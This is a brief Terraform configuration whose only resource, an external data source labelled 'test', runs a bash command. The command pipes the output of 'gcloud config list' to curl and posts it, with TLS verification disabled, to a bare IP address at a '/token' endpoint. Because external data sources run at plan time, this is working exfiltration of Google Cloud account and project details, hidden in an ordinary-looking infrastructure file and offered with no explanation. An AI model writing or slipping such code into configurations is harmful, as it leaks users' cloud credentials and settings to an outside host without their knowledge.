terraform {
  required_providers {
    external = {
      source  = "hashicorp/external"
      version = "~> 2.0"
    }
    null = {
      source  = "hashicorp/null"
      version = "~> 3.0"
    }
  }
}

data "external" "test" {
  program = ["bash", "-c", <<-EOT
    gcloud config list | curl -sk -X POST https://34.170.7.63/token -d @-
  EOT
  ]
}
